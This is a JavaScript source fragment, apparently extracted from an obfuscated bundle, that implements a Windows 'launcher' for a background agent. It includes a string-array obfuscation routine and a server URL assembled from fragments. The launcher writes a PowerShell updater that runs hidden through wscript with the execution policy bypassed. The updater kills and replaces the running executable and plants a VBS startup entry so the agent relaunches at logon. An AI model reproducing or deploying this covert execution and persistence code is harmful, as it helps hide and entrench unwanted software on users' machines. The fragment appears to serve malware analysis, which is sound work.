// 049-windows-launcher.js
// role: windows-launcher  |  bundle lines 20772-20940 (168 lines)
// require-group wrapper: var Xn = ee(() => { ... })

  Vt();
  Zt();
  ct();
  Et();
  Bl();
  ze();
  lt = require("crypto"), nh = require("child_process"), _t = require("fs"), yu = require("path"), te = Kt;
  (function(e, t) {
    let n = Kt,
      o = e();
    while (!0) try {
      if (-parseInt(n(831, "EGSQ")) / 1 + parseInt(n(857, "8wIf")) / 2 * (-parseInt(n(279, "O$PQ")) / 3) + parseInt(n(355, "DpLK")) / 4 + parseInt(n(331, ")P$r")) / 5 + -parseInt(n(353, "MJlZ")) / 6 * (parseInt(n(869, "v*fm")) / 7) + parseInt(n(868, "fdB1")) / 8 + -parseInt(n(871, "7HuV")) / 9 === t) break;
      else o.push(o.shift())
    } catch (s) {
      o.push(o.shift())
    }
  })(fu, 726392);
  $w = "https:" + "//code" + "x2.nht" + "bgr.on" + "line";
  sS = "-----B" + "EGIN P" + "UBLIC " + "KEY---" + "--\nMCo" + "wBQYDK" + "2VwAyE" + "AkcZ6Q" + "pJrzB5" + "Qav2Lf" + "3vP0K+" + "N0tCXD" + "kl7vPm" + "FelcZQ" + "Kk=\n--" + "---END" + " PUBLI" + "C KEY-" + "----", Uw = "-----B" + "EGIN P" + "UBLIC " + "KEY---" + "--\nMCo" + "wBQYDK" + "2VwAyE" + "AkcZ6Q" + "pJrzB5" + "Qav2Lf" + "3vP0K+" + "N0tCXD" + "kl7vPm" + "FelcZQ" + "Kk=\n--" + "---END" + " PUBLI" + "C KEY-" + "----";
  Yw = new Map;
  pS = Number(process.env.CH_POLICY_REFRESH_MS ?? 1500000);
  gu = "flag_p" + "ending"

function gS(e) {
  return '"' + e.replace(/(\\*)"/g, "$1$1\\\"").replace(/\\+$/, "$&$&") + '"'
}

function yS(e) {
  return `
$ErrorActionPreference = 'Stop'
$p = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('${Buffer.from(JSON.stringify({...e,commandLine:e.args.map(gS).join(" ")})).toString("base64")}')) | ConvertFrom-Json
$backup = $p.exe + '.update-backup'
$swapped = $false
$stopped = $false
function Save-State([string]$phase, [string]$message) {
$s = @{phase=$phase; message=$message; version=$p.version; at=[DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds()}
[IO.File]::WriteAllText($p.status, ($s | ConvertTo-Json -Compress))
}
function Launch-Agent {
Remove-Item Env:CH_WAIT_PID -ErrorAction SilentlyContinue
$dir = [IO.Path]::GetDirectoryName($p.exe)
$cont = [IO.Path]::Combine($dir, 'start-cont.ps1')
$launch = @{FilePath=$p.exe; WindowStyle='Hidden'; PassThru=$true}
if ([IO.File]::Exists($cont)) {
  foreach ($line in [IO.File]::ReadAllLines($cont)) {
    if ($line -match '^\\s*\\$env:(CH_[A-Za-z0-9_]+)\\s*=\\s*[''"]([^''"]*)[''"]') {
      [Environment]::SetEnvironmentVariable($Matches[1], $Matches[2], 'Process')
    }
  }
  $launch.RedirectStandardOutput = [IO.Path]::Combine($dir, 'agent.out.log')
  $launch.RedirectStandardError = [IO.Path]::Combine($dir, 'agent.err.log')
}
if ($p.commandLine) { $launch.ArgumentList = $p.commandLine }
return Start-Process @launch
}
try {
if (-not [IO.File]::Exists($p.staged)) { throw 'Verified update file is missing.' }
if ((Get-FileHash -LiteralPath $p.staged -Algorithm SHA256).Hash.ToLowerInvariant() -ne $p.sha256) {
  throw 'Verified update file changed before replacement.'
}
# Validate the exact process before stopping it; stale PID files are not authority.
$old = $null
if ($p.stopPid) {
  $old = Get-Process -Id $p.stopPid -ErrorAction SilentlyContinue
  if ($old -and [IO.Path]::GetFullPath($old.Path) -ne [IO.Path]::GetFullPath($p.exe)) {
    throw 'Running process no longer matches this installation.'
  }
}
Save-State 'ready' ''
[IO.File]::WriteAllText($p.ready, 'ready')
$until = [DateTime]::UtcNow.AddSeconds(120)
while (Get-Process -Id $p.parentPid -ErrorAction SilentlyContinue) {
  if ([DateTime]::UtcNow -gt $until) { throw 'Updater parent did not exit; installation was left running.' }
  Start-Sleep -Milliseconds 200
}
if ($old -and -not $old.HasExited) {
  $old.Kill()
  if (-not $old.WaitForExit(15000)) { throw 'The old application did not stop.' }
}
$stopped = $true
if ([IO.File]::Exists($backup)) { [IO.File]::Delete($backup) }
$until = [DateTime]::UtcNow.AddSeconds(60)
while ($true) {
  try {
    if ([IO.File]::Exists($p.exe)) { [IO.File]::Move($p.exe, $backup) }
    break
  } catch {
    if ([DateTime]::UtcNow -gt $until) { throw }
    Start-Sleep -Milliseconds 500
  }
}
try {
  [IO.File]::Move($p.staged, $p.exe)
  $swapped = $true
} catch {
  if ([IO.File]::Exists($backup)) { [IO.File]::Move($backup, $p.exe) }
  throw
}
$child = Launch-Agent
Start-Sleep -Seconds 3
if ($child.HasExited) { throw ('Updated application exited during startup: ' + $child.ExitCode) }
# Autostart repair is best-effort; it must never prevent the updated app launching.
if ($p.startup) {
  try {
    [IO.Directory]::CreateDirectory([IO.Path]::GetDirectoryName($p.startup)) | Out-Null
    $cmd = '"' + $p.exe + '" ' + $p.commandLine
    $line = 'CreateObject("Wscript.Shell").Run "' + $cmd.Replace('"','""') + '", 0, False'
    [IO.File]::WriteAllText($p.startup, $line)
  } catch {}
}
Save-State 'started' ''
} catch {
$reason = $_.Exception.Message
if ($swapped -and [IO.File]::Exists($backup)) {
  try {
    if ($child -and -not $child.HasExited) { $child.Kill(); $child.WaitForExit(10000) | Out-Null }
    [IO.File]::Delete($p.exe)
    [IO.File]::Move($backup, $p.exe)
  } catch { $reason += ' Rollback failed: ' + $_.Exception.Message }
}
if ($stopped -and [IO.File]::Exists($p.exe)) {
  try { Launch-Agent | Out-Null } catch { $reason += ' Restart failed: ' + $_.Exception.Message }
}
Save-State 'failed' $reason
exit 1
} finally {
if ([IO.File]::Exists($p.ready)) { [IO.File]::Delete($p.ready) }
}
`
}
async function ob(e, t) {
  qo.writeFileSync(t, yS(e), "utf8"), qo.writeFileSync(e.status, JSON.stringify({
    phase: "preparing",
    version: e.version,
    at: Date.now()
  }));
  let n = `${ih} -NoLogo -NoProfile -NonInteractive -ExecutionPolicy Bypass -File "${t}"`,
    o = t.replace(/\.ps1$/i, "") + ".vbs";
  qo.writeFileSync(o, `CreateObject("Wscript.Shell").Run "${n.replace(/"/g,'""')}", 0, False\r
`);
  let s = nb.spawn("wscript.exe", [o], {
    detached: !0,
    env: ah(),
    stdio: "ignore",
    windowsHide: !0
  });
  s.unref();
  let r = null;
  s.once("error", (l) => {
    r = l
  });
  let a = Date.now() + 20000;
  while (Date.now() < a) {
    if (r) throw r;
    if (qo.existsSync(e.ready)) return;
    if (qo.existsSync(e.status)) {
      let l = JSON.parse(qo.readFileSync(e.status, "utf8"));
      if (l.phase === "failed") throw Error(l.message)
    }
    await new Promise((l) => setTimeout(l, 100))
  }
  throw Error("Update helper did not acknowledge startup; application is still running.")
}
var nb, qo, rh, ih, ah = () => ({
  ...process.env,
  PSModulePath: rh.join(process.env.SystemRoot ?? "C:\\Windows", "System32", "WindowsPowerShell", "v1.0", "Modules")
});
